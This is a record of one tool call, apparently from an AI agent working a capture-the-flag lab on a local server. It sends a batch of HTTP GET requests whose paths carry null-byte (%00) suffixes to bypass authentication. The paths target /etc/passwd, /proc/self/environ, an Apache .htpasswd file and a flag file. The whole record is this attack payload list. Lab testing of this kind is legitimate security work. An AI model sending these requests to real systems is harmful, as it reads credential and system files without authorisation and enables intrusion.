# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, test /%00 directory behavior and UserDir patterns with null byte auth bypass","directly_call_identifier":"null_byte_directory_and_userdir","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32829","concurrent":10,"delay-seconds":0,"https":"auto","max-body-size":4096,"method":"GET","paths":"|%00\n/~root%00\n/~flag%00\n/~admin%00\n/~www%00\n/..%00\n/index%00\n/secret%00\n/data%00\n/private%00\n/hidden%00\n/ctf%00\n/flag/..%00\n/uploads%00\n/tmp%00\n/var%00\n/home%00\n/root%00\n/proc%00\n/proc/self/cmdline%00\n/proc/self/environ%00\n/etc/passwd%00\n/etc/apache2/.htpasswd%00\n/var/www/html/.htaccess%00\n/var/www/html/flag%00","redirect-times":0,"timeout":5}}
```

